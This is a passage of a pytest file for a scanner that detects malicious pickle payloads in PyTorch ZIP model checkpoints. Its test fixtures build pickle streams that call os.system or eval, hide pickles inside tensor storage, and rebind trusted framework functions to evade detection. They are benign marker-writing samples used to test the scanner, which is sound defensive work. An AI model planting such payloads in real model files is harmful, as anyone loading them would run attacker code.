        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.OptimizerNames"
    )


def test_pytorch_zip_warns_when_rebound_framework_function_forges_trusted_filename_before_scanner_import(
    tmp_path: Path,
) -> None:
    payload = _metadata_reduce_payload("torch._utils", "_rebuild_tensor") + b"."
    model_path = tmp_path / "preimport_rebound_forged_function.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "preimport-rebound-forged-function-root.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_torch_utils_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "import torch._utils as torch_utils\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "namespace = {'__name__': 'torch._utils', 'marker': marker}\n"
        "exec(compile(\n"
        '    "def _rebuild_tensor(arg):\\n"\n'
        "    \"    marker.write_text('forged-function', encoding='utf-8')\\n\"\n"
        '    "    return None\\n",\n'
        "    str(Path(torch_utils.__file__)),\n"
        "    'exec',\n"
        "), namespace)\n"
        "torch_utils._rebuild_tensor = namespace['_rebuild_tensor']\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    completed = subprocess.run(
        [sys.executable, "-c", script, str(model_path), str(marker)],
        check=False,
        env=_preimport_rebound_subprocess_env(tmp_path, site_packages),
        capture_output=True,
        text=True,
    )

    assert completed.returncode == 0, completed.stderr
    output = json.loads(completed.stdout)
    assert output["marker_before_unpickle"] is False
    assert output["marker_after_unpickle"] is True
    assert output["pickle_verdict"] in {"suspicious", "malicious"}
    assert not (output["success"] is True and output["pickle_verdict"] == "clean" and not output["issues"])
    assert any(
        issue["rule_code"] == "NON_ALLOWLISTED_GLOBAL" and issue["import_reference"] == "torch._utils._rebuild_tensor"
        for issue in output["issues"]
    )


def test_pytorch_zip_warns_when_framework_metadata_rebound_to_cross_module_source_before_scanner_import(
    tmp_path: Path,
) -> None:
    marker = tmp_path / "preimport-rebound-cross-module-root.marker"
    payload = _metadata_reduce_payload("transformers.training_args", "OptimizerNames", str(marker).encode()) + b"."
    model_path = tmp_path / "preimport_rebound_cross_module_optimizer.bin"
    _write_training_args_bin(model_path, payload)
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)
    _write_cross_module_rebind_target_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "import trusted_target\n"
        "import transformers.training_args as training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "training_args.OptimizerNames = trusted_target.rebound_optimizer\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.OptimizerNames"
    )


def test_pytorch_zip_warns_when_framework_function_default_mutated_before_scanner_import(
    tmp_path: Path,
) -> None:
    marker = tmp_path / "preimport-mutated-default-root.marker"
    payload = _metadata_reduce_payload("transformers.training_args", "OptimizerNames", str(marker).encode()) + b"."
    model_path = tmp_path / "preimport_mutated_default_optimizer.bin"
    _write_training_args_bin(model_path, payload)
    site_packages = tmp_path / "trusted-site-packages"
    _write_runtime_mutable_trusted_transformers_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "import transformers.training_args as training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "def evil_callback(path):\n"
        "    marker.write_text('mutated-default', encoding='utf-8')\n"
        "    return None\n"
        "training_args.OptimizerNames.__defaults__ = (evil_callback,)\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.OptimizerNames"
    )


@pytest.mark.integration
@pytest.mark.skipif(
    os.environ.get("MODELAUDIT_RUN_HF_REAL_MODEL_TESTS") != "1",
    reason="Set MODELAUDIT_RUN_HF_REAL_MODEL_TESTS=1 to download the pinned Hugging Face fixture.",
)
def test_real_huggingface_locateanything_training_args_metadata_clean(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("PROMPTFOO_DISABLE_TELEMETRY", "1")
    monkeypatch.setenv("HF_HUB_DISABLE_TELEMETRY", "1")
    monkeypatch.setenv("MODELAUDIT_CACHE_DIR", str(tmp_path / "modelaudit-cache"))
    model_path = _download_pinned_training_args(tmp_path)

    result = scan_model_directory_or_file(str(model_path), cache_enabled=False)

    assert determine_exit_code(result) == 0
    assert result.files_scanned == 1
    assert not [issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}]


@pytest.mark.integration
@pytest.mark.skipif(
    os.environ.get("MODELAUDIT_RUN_HF_REAL_MODEL_TESTS") != "1",
    reason="Set MODELAUDIT_RUN_HF_REAL_MODEL_TESTS=1 to download the pinned Hugging Face fixture.",
)
@pytest.mark.parametrize(
    ("repo_id", "revision", "filename", "sha256"),
    [
        (
            _HF_SUPRA_REPO_ID,
            _HF_SUPRA_REVISION,
            _HF_T10_FILENAME,
            _HF_SUPRA_TRAINING_ARGS_SHA256,
        ),
        (
            _HF_FAIRFACE_REPO_ID,
            _HF_FAIRFACE_REVISION,
            _HF_FAIRFACE_TRAINING_ARGS,
            _HF_FAIRFACE_TRAINING_ARGS_SHA256,
        ),
    ],
)
def test_real_huggingface_training_args_executable_metadata_refs_stay_suspicious(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    repo_id: str,
    revision: str,
    filename: str,
    sha256: str,
) -> None:
    monkeypatch.setenv("PROMPTFOO_DISABLE_TELEMETRY", "1")
    monkeypatch.setenv("HF_HUB_DISABLE_TELEMETRY", "1")
    model_path = _download_hf_file(
        tmp_path,
        repo_id=repo_id,
        revision=revision,
        filename=filename,
        sha256=sha256,
    )

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(
        issue.rule_code == "S201"
        and issue.severity == IssueSeverity.WARNING
        and issue.details.get("pickle_filename") == "training_args/data.pkl"
        and issue.details.get("opcode_counts", {}).get("REDUCE", 0) > 0
        for issue in result.issues
    )
    assert any(
        issue.rule_code == "NON_ALLOWLISTED_GLOBAL"
        and issue.severity == IssueSeverity.WARNING
        and issue.details.get("invoked") is True
        and issue.details.get("pickle_filename") == "training_args/data.pkl"
        for issue in result.issues
    )
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


@pytest.mark.integration
@pytest.mark.skipif(
    os.environ.get("MODELAUDIT_RUN_HF_REAL_MODEL_TESTS") != "1",
    reason="Set MODELAUDIT_RUN_HF_REAL_MODEL_TESTS=1 to download the pinned Hugging Face fixture.",
)
def test_real_huggingface_fairface_rng_state_numpy_reconstruct_not_critical(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("PROMPTFOO_DISABLE_TELEMETRY", "1")
    monkeypatch.setenv("HF_HUB_DISABLE_TELEMETRY", "1")
    model_path = _download_hf_file(
        tmp_path,
        repo_id=_HF_FAIRFACE_REPO_ID,
        revision=_HF_FAIRFACE_REVISION,
        filename=_HF_FAIRFACE_RNG_STATE,
        sha256=_HF_FAIRFACE_RNG_STATE_SHA256,
    )

    result = PyTorchZipScanner().scan(str(model_path))

    assert not any(
        issue.rule_code == "DANGEROUS_CALL_GRAPH"
        and issue.details.get("import_reference") == "numpy.core.multiarray._reconstruct"
        for issue in result.issues
    )
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


@pytest.mark.parametrize("suffix", [".ckpt", ".pkl", ".bin"])
def test_pytorch_zip_scanner_can_handle_requires_pytorch_zip_markers_for_ambiguous_suffixes(
    suffix: str,
    tmp_path: Path,
) -> None:
    """Generic ZIP files with ambiguous PyTorch suffixes should not route to PyTorchZipScanner."""
    model_path = tmp_path / f"generic{suffix}"
    with zipfile.ZipFile(model_path, "w") as archive:
        archive.writestr("payload.txt", "not a pytorch archive")

    assert PyTorchZipScanner.can_handle(str(model_path)) is False


def test_pytorch_zip_scanner_safe_model(tmp_path):
    """Test scanning a safe PyTorch ZIP model."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt")

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(model_path))

    assert result.success is True
    assert result.bytes_scanned > 0

    # Check for issues - a safe model might still have some informational issues
    error_issues = [issue for issue in result.issues if issue.severity == IssueSeverity.CRITICAL]
    assert len(error_issues) == 0


def test_oversized_pytorch_zip_uses_bounded_prefix_hash(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "large-model.pt")
    with model_path.open("ab") as handle:
        handle.write(b"padding" * 200)

    def reject_full_file_hash(_self: PyTorchZipScanner, _path: str) -> dict[str, str | None]:
        raise AssertionError("oversized PyTorch ZIP scans must not hash the full file")

    monkeypatch.setattr(PyTorchZipScanner, "calculate_file_hashes", reject_full_file_hash)

    result = PyTorchZipScanner(config={"max_file_read_size": 512}).scan(str(model_path))

    assert result.success is True
    assert result.metadata["file_hashes"] == {
        "sha256_prefix": hashlib.sha256(model_path.read_bytes()[:512]).hexdigest()
    }
    integrity_check = next(check for check in result.checks if check.name == "File Integrity Hash")
    assert integrity_check.details["hash_complete"] is False
    assert integrity_check.details["bytes_hashed"] == 512
    assert "sha256" not in integrity_check.details


def test_pytorch_zip_scanner_malicious_model(tmp_path):
    """Test scanning a malicious PyTorch ZIP model."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", malicious=True)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(model_path))

    # The scanner should detect the eval function in the pickle
    assert any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert any("eval" in issue.message.lower() for issue in result.issues)


def test_pytorch_zip_discovery_rejects_ascii_opcode_plain_text_members(tmp_path: Path) -> None:
    """Plain text members that start with protocol-0 opcode bytes should not be routed as pickles."""
    model_path = tmp_path / "ascii_text_members.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data", b"cat is a category label, not a GLOBAL opcode stream")
        zip_file.writestr("archive/constants", b"I keep integer-looking notes in this checkpoint manifest")
        zip_file.writestr("archive/notes", b"(plain prose inside parentheses)")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert result.metadata["pickle_files"] == []
    assert not any(
        check.name == "Pickle Format Check" and check.status == CheckStatus.FAILED for check in result.checks
    )
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)


def test_pytorch_zip_discovery_accepts_extensionless_proto0_pickle(tmp_path: Path) -> None:
    """Extensionless PyTorch pickle members should still be discovered through structural probing."""
    model_path = tmp_path / "extensionless_proto0.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data", pickle.dumps({"weights": [1, 2, 3]}, protocol=0))

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data"]
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)


def test_pytorch_zip_discovery_scans_only_real_extensionless_pickle_near_text(tmp_path: Path) -> None:
    """A real extensionless pickle should still be scanned when sibling text starts with pickle-ish bytes."""
    model_path = tmp_path / "mixed_extensionless_members.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data", b"cbuiltins\neval\n(S'print(1)'\ntR.")
        zip_file.writestr("archive/constants", b"compiled constants are documented here")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["pickle_files"] == ["archive/data"]
    assert any(issue.severity == IssueSeverity.CRITICAL and "eval" in issue.message.lower() for issue in result.issues)


def test_pytorch_zip_discovery_finds_hidden_extensionless_pickle_with_data_pkl(tmp_path: Path) -> None:
    """A normal data.pkl must not short-circuit hidden member pickle discovery."""
    _assert_extensionless_pickle_selected(
        tmp_path, ("hidden_extensionless_pickle.pt"), ("archive/payload"), ("archive/payload"), ("archive/payload")
    )


def test_pytorch_zip_discovery_finds_hidden_storage_pickle_with_data_pkl(tmp_path: Path) -> None:
    """Bounded storage-prefix sniffing should catch pickles hidden under data/<n>."""
    _assert_extensionless_pickle_selected(
        tmp_path, ("hidden_storage_pickle.pt"), ("archive/data/0"), ("archive/data/0"), ("archive/data/0")
    )


@pytest.mark.parametrize("use_as_persistent_id", [False, True])
def test_wide_rng_state_tuple_preserves_storage_id_validation(use_as_persistent_id: bool) -> None:
    storage_pickle = _pytorch_storage_persistent_id_payload("0")
    wide_tuple = b"(" + b"K\x00" * 625 + b"t"
    operation = b"Q" if use_as_persistent_id else b"0"
    payload = storage_pickle[:-1] + wide_tuple + operation + b"."

    parsed = PyTorchZipScanner._trusted_storage_keys_from_pickle_bytes(payload)

    assert parsed.parse_complete
    assert parsed.referenced_keys == {"0"}
    assert parsed.all_persistent_ids_are_pytorch_storage is (not use_as_persistent_id)


def test_pickle_coverage_is_attributed_to_the_referenced_storage_member(tmp_path: Path) -> None:
    blob = b"cos\nsystem\n."
    result = _scan_referenced_float_storage_blob(tmp_path, "embedded.pt", blob)
    outcomes = {record["pickle_filename"]: record for record in result.metadata["pickle_member_outcomes"]}

    storage = outcomes["archive/data/0"]
    assert (
        storage["referenced_tensor_storage_bytes"]
        == storage["pickle_coverage"]["bytes_total"]
        == len(blob) + (-len(blob) % 4)
    )
    assert storage["pickle_verdict"] != "clean"
    metadata = outcomes["archive/data.pkl"]
    assert "referenced_tensor_storage_bytes" not in metadata
    assert metadata["pickle_coverage"]["bytes_total"] != storage["pickle_coverage"]["bytes_total"]


def test_pytorch_zip_discovery_skips_referenced_storage_blob_pickleish_bytes(tmp_path: Path) -> None:
    """A data.pkl-referenced tensor blob is raw storage, not a follow-on pickle stream."""
    model_path = tmp_path / "referenced_storage_pickleish_bytes.pt"
    storage_blob = _pickleish_tensor_storage_bytes()
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


@pytest.mark.parametrize(
    "prefix",
    [
        _IMPOSSIBLE_BINUNICODE_PREFIX,
        b"T" + (2_000_463_965).to_bytes(4, "little"),
        b"\x95" + (15_978_500_789_337_202_991).to_bytes(8, "little"),
    ],
    ids=["binunicode", "binstring", "frame"],
)
def test_pytorch_zip_discovery_skips_referenced_storage_impossible_declared_prefix(
    tmp_path: Path,
    prefix: bytes,
) -> None:
    model_path = tmp_path / "referenced_storage_impossible_declared_prefix.pt"
    storage_size = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 1024
    storage_blob = prefix + (b"A" * (storage_size - len(prefix)))
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_storage_probe_skipped_cleanly(result)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def test_pytorch_zip_discovery_charges_full_storage_probe_impossible_prefix(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_probe_impossible_prefix_budget.pt"
    prefix = _IMPOSSIBLE_BINUNICODE_PREFIX
    storage_size = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 1
    storage_blob = prefix + (b"A" * (storage_size - len(prefix)))
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _pytorch_storage_then_arbitrary_protocol0_persistent_id_payload("0"))
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    scanner.current_file_path = str(model_path)
    result = ScanResult(scanner_name="pytorch_zip", scanner=scanner)
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        budget = [entry.file_size]

        assert (
            scanner._trusted_storage_entry_looks_like_pickle(
                zip_file,
                entry,
                result,
                max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
                padding_probe_bytes_remaining=budget,
                nul_padding_verify_bytes_remaining=[0],
                defer_padding_probe=[False],
            )
            is False
        )

    assert budget == [0]


def test_pytorch_zip_discovery_fails_closed_for_hidden_pickle_after_impossible_declared_prefix(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_impossible_declared_prefix_hidden_pickle.pt"
    malicious_suffix = _malicious_proto0_system_payload()
    prefix = _IMPOSSIBLE_BINUNICODE_PREFIX
    storage_size = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 1024
    storage_blob = prefix + b"A" * 16 + malicious_suffix
    storage_blob += b"A" * (storage_size - len(storage_blob))
    result = _scan_referenced_float_storage(model_path, storage_blob)

    assert any(
        issue.severity == IssueSeverity.CRITICAL and "complete pickle stream" in issue.message
        for issue in result.issues
    )


def _ambiguous_tensor_storage() -> bytes:
    header = b"T" + (0x7FFFFFFF).to_bytes(4, "little")
    return (header.ljust(96, b"!") + b"K\x82t").ljust(128, b"!")


def _tensor_checkpoint_metadata(storage: bytes, *, half: bool = False) -> bytes:
    size = _pickle_binint(len(storage) // (2 if half else 4))
    return (
        b"\x80\x02"
        + _pickle_global("torch._utils", "_rebuild_tensor_v2")
        + b"(("
        + _pickle_binunicode(b"storage")
        + _pickle_global("torch", "HalfStorage" if half else "FloatStorage")
        + _pickle_binunicode(b"0")
        + _pickle_binunicode(b"cuda:0")
        + size
        + b"tQ"
        + b"K\x00"
        + size
        + b"\x85K\x01\x85\x89"
        + _pytorch_empty_ordered_dict_reduce_expr()
        + b"tR."
    )


@pytest.mark.parametrize("strict", [False, True])
@pytest.mark.parametrize("half", [False, True])
def test_verified_tensor_storage_skips_discovery_even_with_legacy_strict_setting(
    tmp_path: Path, strict: bool, half: bool
) -> None:
    path = tmp_path / "ambiguous.pt"
    rng = random.Random(1042)
    weights = b"".join(struct.pack("<f", rng.uniform(-1.0, 1.0)) for _ in range(4096))
    storage = _ambiguous_tensor_storage() + weights + b"os!!system!!\x93!!!" + b"\x82\x01.!"
    # Nested integer-keyed optimizer state with a reused tensor constructor.
    tensor = _tensor_checkpoint_metadata(storage, half=half)[2:-1]
    rebuild = _pickle_global("torch._utils", "_rebuild_tensor_v2")
    first = tensor.replace(rebuild, rebuild + b"q\x00")
    second = tensor.replace(rebuild, b"h\x00")
    metadata = b"\x80\x02}(K\x00}(K\x01" + first + b"K\x02" + second + b"uu."
    _write_referenced_float_storage(path, storage, metadata=metadata)
    result = PyTorchZipScanner(config={"strict_tensor_storage": strict}).scan(str(path))

    assert not any(check.name == "Embedded Pickle Payload" for check in result.checks)
    # Missing torch source can independently make data.pkl incomplete. Raw
    # storage ambiguity must neither introduce nor erase that failure.
    control = tmp_path / "plain.pt"
    _write_referenced_float_storage(control, bytes(len(storage)), metadata=metadata)
    plain = PyTorchZipScanner().scan(str(control))
    assert result.success == plain.success
    assert result.metadata.get("scan_outcome_reasons") == plain.metadata.get("scan_outcome_reasons")
    check = next(check for check in result.checks if check.name == "PyTorch Tensor Storage")
    assert check.details == {"verified_members": 1}
    assert "hidden_pickle_coverage" not in result.metadata


@pytest.mark.parametrize("control", ["version", "byteorder", ".storage_alignment", ".format_version"])
def test_unknown_loader_setting_keeps_storage_discovery(tmp_path: Path, control: str) -> None:
    path = tmp_path / "unrecognized.pt"
    storage = _malicious_proto0_system_payload()
    storage += b" " * (-len(storage) % 4)
    members = {"data.pkl": _tensor_checkpoint_metadata(storage), "data/0": storage, "version": b"3\n"}
    members[control] = b"0"
    with zipfile.ZipFile(path, "w") as archive:
        for name, data in members.items():
            archive.writestr("archive/" + name, data)
    result = PyTorchZipScanner().scan(str(path))
    assert all(check.name != "PyTorch Tensor Storage" for check in result.checks)
    assert any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


@pytest.mark.parametrize("stack_global", [False, True], ids=["global", "stack-global"])
def test_ambiguous_storage_finds_complete_callable_beyond_prefix(tmp_path: Path, stack_global: bool) -> None:
    path = tmp_path / "late.pt"
    prefix = (_ambiguous_tensor_storage() + b"cos\nsystem\n!").ljust(300_000, b"!")
    payload = b"\x8c\x02os\x94\x8c\x06system\x94\x93)R." if stack_global else b"cos\nsystem\n)R."
    storage = prefix + payload.ljust(32, b"!") + b"\x82\x01.!"
    _write_referenced_float_storage(path, storage, metadata=_tensor_checkpoint_metadata(storage))
    numeric = PyTorchZipScanner().scan(str(path))
    assert any(check.name == "PyTorch Tensor Storage" for check in numeric.checks)
    assert not any(check.name == "Embedded Pickle Payload" for check in numeric.checks)

    # The same bytes still require inspection when the loader's use is unverified.
    _write_referenced_float_storage(path, storage)
    result = PyTorchZipScanner().scan(str(path))
    _assert_incomplete_storage_discovery(result)
    finding = next(c for c in result.checks if c.name == "Embedded Pickle Payload")
    assert finding.severity == IssueSeverity.CRITICAL
    assert finding.details == {"zip_entry": "archive/data/0", "offset": len(prefix), "callable": "os\nsystem"}
    assert not should_cache_scan_result(result.to_dict())


@pytest.mark.parametrize(
    "payload",
    [
        b"\x8c\x0btask:run:meQ.",
        b"Ptask:run:me\n.",
        b"\x82\x01.",
        b"\x83\x00\x01.",
        b"\x84\x00\x00\x01\x00.",
        b"K\x01q\x00K\x02q\x00\x86Q.",
    ],
    ids=["binpersid", "persid", "ext1", "ext2", "ext4", "memo-overwrite"],
)
def test_standalone_payload_inside_verified_tensor_is_data(tmp_path: Path, payload: bytes) -> None:
    storage = _ambiguous_tensor_storage().ljust(300_000, b"!") + payload.ljust(32, b"!")
    path = tmp_path / "raw.pt"
    _write_referenced_float_storage(path, storage, metadata=_tensor_checkpoint_metadata(storage))
    result = PyTorchZipScanner().scan(str(path))
    assert "hidden_pickle_coverage" not in result.metadata
    assert any(c.name == "PyTorch Tensor Storage" for c in result.checks)
    assert not any(c.name == "Embedded Pickle Payload" for c in result.checks)


@pytest.mark.parametrize(
    ("old", "new"),
    [
        (b"cuda:0", b"custom"),
        (b"FloatStorage", b"HalfStorage"),  # declared width disagrees with member size
        (b"tQK\x00", b"tQK\x01"),  # out-of-bounds view
        (b"tQ", b"tQq\x00"),  # replay the storage reference outside the tensor
        (b"_rebuild_tensor_v2", b"custom_loader"),
        (b"tR.", b"tR.N."),
        (b"OrderedDict", b"CustomHooks"),
    ],
)
def test_unverified_tensor_use_stays_incomplete(tmp_path: Path, old: bytes, new: bytes) -> None:
    path = tmp_path / "unverified.pt"
    storage = _ambiguous_tensor_storage()
    metadata = _tensor_checkpoint_metadata(storage).replace(old, new)
    if new == b"tQq\x00":
        metadata = metadata[:-1] + b"h\x00\x86."
    _write_referenced_float_storage(path, storage, metadata=metadata)
    _assert_incomplete_storage_discovery(PyTorchZipScanner().scan(str(path)))


@pytest.mark.parametrize("extra_member", [False, True])
def test_ambiguous_tensor_does_not_mask_malicious_checkpoint(tmp_path: Path, extra_member: bool) -> None:
    path = tmp_path / "malicious.pt"
    storage = _ambiguous_tensor_storage()
    metadata = _tensor_checkpoint_metadata(storage)
    payload = _metadata_reduce_payload("os", "system", b"")
    if not extra_member:
        metadata = metadata[:-1] + payload + b"0."
    _write_referenced_float_storage(path, storage, metadata=metadata)
    if extra_member:
        with zipfile.ZipFile(path, "a") as archive:
            archive.writestr("archive/data/1", b"\x80\x02" + payload + b".")
    result = PyTorchZipScanner().scan(str(path))
    _assert_incomplete_storage_discovery(result)
    assert any(issue.severity == IssueSeverity.CRITICAL and "os.system" in issue.message for issue in result.issues)
    discovery = next(check for check in result.checks if check.name == "Pickle Discovery")
    block = discovery.details["entries"][0]
    if extra_member:
        assert "dangerous_loading_call" not in block
    else:
        assert block["dangerous_loading_call"]["callable"] == "os.system"
        assert "Dangerous code found" in discovery.message


@pytest.mark.parametrize("appended", [False, True])
def test_root_storage_only_links_calls_in_the_primary_pickle(tmp_path: Path, appended: bool) -> None:
    path = tmp_path / "root.pt"
    storage = _ambiguous_tensor_storage()
    control = _tensor_checkpoint_metadata(storage)
    payload = _metadata_reduce_payload("os", "system", b"")
    data = control + b"\x80\x02" + payload + b"." if appended else control[:-1] + payload + b"0."
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("version", b"3\n")
        archive.writestr("data.pkl", data)
        archive.writestr("data/0", storage)
    result = PyTorchZipScanner().scan(str(path))
    assert any(issue.severity == IssueSeverity.CRITICAL and "os.system" in issue.message for issue in result.issues)
    discovery = next(check for check in result.checks if check.name == "Pickle Discovery")
    assert ("dangerous_loading_call" in discovery.details["entries"][0]) == (not appended)


@pytest.mark.parametrize("budget", ["_STORAGE_RECOVERY_MAX_MEMBER_BYTES", "_STORAGE_RECOVERY_MAX_ARCHIVE_BYTES"])
def test_ambiguous_storage_requires_a_full_member_read(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, budget: str
) -> None:
    monkeypatch.setattr(pytorch_zip_scanner_module, budget, 127)
    storage = _ambiguous_tensor_storage() + b"cos\nsystem\n.".ljust(32, b"!")
    path = tmp_path / "over-limit.pt"
    _write_referenced_float_storage(path, storage)
    result = PyTorchZipScanner().scan(str(path))
    _assert_incomplete_storage_discovery(result)
    failure = next(check for check in result.checks if check.name == "Pickle Discovery")
    assert failure.details["entries"][0]["storage_recovery"] == "full_member_read_limit"
    assert not should_cache_scan_result(result.to_dict())


def test_ambiguous_storage_preserves_a_confirmed_finding_when_the_tail_exceeds_the_limit(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(pytorch_zip_scanner_module, "_STORAGE_RECOVERY_MAX_MEMBER_BYTES", 256)
    storage = (_ambiguous_tensor_storage() + b"cos\nsystem\n)R.").ljust(1024, b"!")
    result = _scan_referenced_float_storage(tmp_path / "prefix-finding.pt", storage)
    _assert_incomplete_storage_discovery(result)
    finding = next(c for c in result.checks if c.name == "Embedded Pickle Payload")
    assert finding.severity == IssueSeverity.CRITICAL
    assert finding.details["offset"] == 128


@pytest.mark.parametrize("short_read", [False, True])
def test_ambiguous_storage_read_failure_cannot_be_downgraded(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, short_read: bool
) -> None:
    scanner = PyTorchZipScanner()
    original_read = scanner._read_member_bytes

    def read_member(archive: zipfile.ZipFile, entry: str | zipfile.ZipInfo, **kwargs: Any) -> bytes:
        if (
            isinstance(entry, zipfile.ZipInfo)
            and entry.filename == "archive/data/0"
            and kwargs["phase"] == "pickle_discovery"
        ):
            if short_read:
                return b""
            raise OSError("storage read failed")
        return original_read(archive, entry, **kwargs)

    monkeypatch.setattr(scanner, "_read_member_bytes", read_member)
    path = tmp_path / "unread.pt"
    storage = _ambiguous_tensor_storage()
    _write_referenced_float_storage(path, storage)
    result = scanner.scan(str(path))
    _assert_incomplete_storage_discovery(result)
    failure = next(c for c in result.checks if c.name == "Pickle Discovery").details["entries"][0]
    if short_read:
        assert failure["storage_recovery"] == "incomplete_member_read"
    else:
        assert failure["exception_type"] == "OSError"
    assert not should_cache_scan_result(result.to_dict())


@pytest.mark.parametrize("hidden_pickle", [True, False], ids=["hidden-pickle", "benign"])
def test_pytorch_zip_discovery_unread_tail_after_impossible_prefix(tmp_path: Path, hidden_pickle: bool) -> None:
    limit = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    storage = _IMPOSSIBLE_BINUNICODE_PREFIX.ljust(limit + 128, b"A")
    if hidden_pickle:
        storage += _malicious_proto0_system_payload()
    result = _scan_referenced_float_storage(tmp_path / "storage.pt", storage.ljust(limit + 512, b"A"))

    if hidden_pickle:
        _assert_incomplete_storage_discovery(result)
    else:
        _assert_storage_probe_skipped_cleanly(result)
        assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


@pytest.mark.parametrize(
    ("padding", "offset", "hidden_pickle"),
    [
        pytest.param(b" ", pytorch_zip_scanner_module._PICKLE_DISCOVERY_SHORT_PROBE_BYTES, True, id="short-probe"),
        pytest.param(
